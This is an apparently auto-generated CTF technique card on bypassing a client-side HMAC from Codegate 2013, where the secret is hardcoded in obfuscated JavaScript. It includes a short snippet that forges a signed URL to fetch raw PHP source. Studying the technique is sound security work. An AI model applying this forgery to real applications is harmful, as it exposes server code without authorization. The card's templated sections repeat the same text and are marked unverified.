# CTF Web - Advanced Client-Side Attacks - Client-Side HMAC Bypass via Leaked JS Secret (Codegate 2013)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6AC579C0BBD07C93`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#client-side-hmac-bypass-via-leaked-js-secret-codegate-2013
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Application builds request URLs client-side with an HMAC parameter. The secret key is hardcoded in obfuscated JavaScript.

## Concept

Apply the documented Client-Side HMAC Bypass via Leaked JS Secret (Codegate 2013) technique when a challenge shows the same pattern.

## Objective

Apply the documented Client-Side HMAC Bypass via Leaked JS Secret (Codegate 2013) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed.

## Indicators

- Application builds request URLs client-side with an HMAC parameter. The secret key is hardcoded in obfuscated JavaScript.
- Client-Side HMAC Bypass via Leaked JS Secret (Codegate 2013)

## Phases

### analysis: Recognize Client-Side HMAC Bypass via Leaked JS Secret (Codegate 2013)

Application builds request URLs client-side with an HMAC parameter. The secret key is hardcoded in obfuscated JavaScript.

### exploitation: Client-Side HMAC Bypass via Leaked JS Secret (Codegate 2013)

Apply the documented client-side hmac bypass via leaked js secret (codegate 2013) technique with challenge-specific parameters and inspect the result.

```javascript
// Discovered in deobfuscated main.js:
function buildUrl(page) {
    var sig = calcSHA1(page + "Ace in the Hole");  // Hardcoded secret
    return "/load?p=" + page + "&s=" + sig;
}

// Exploit: call the leaked global function in browser console
var forgedUrl = "/load?p=index.php&s=" + calcSHA1("index.php" + "Ace in the Hole");
// Fetching index.php via the p parameter returns raw PHP source code
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#client-side-hmac-bypass-via-leaked-js-secret-codegate-2013

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
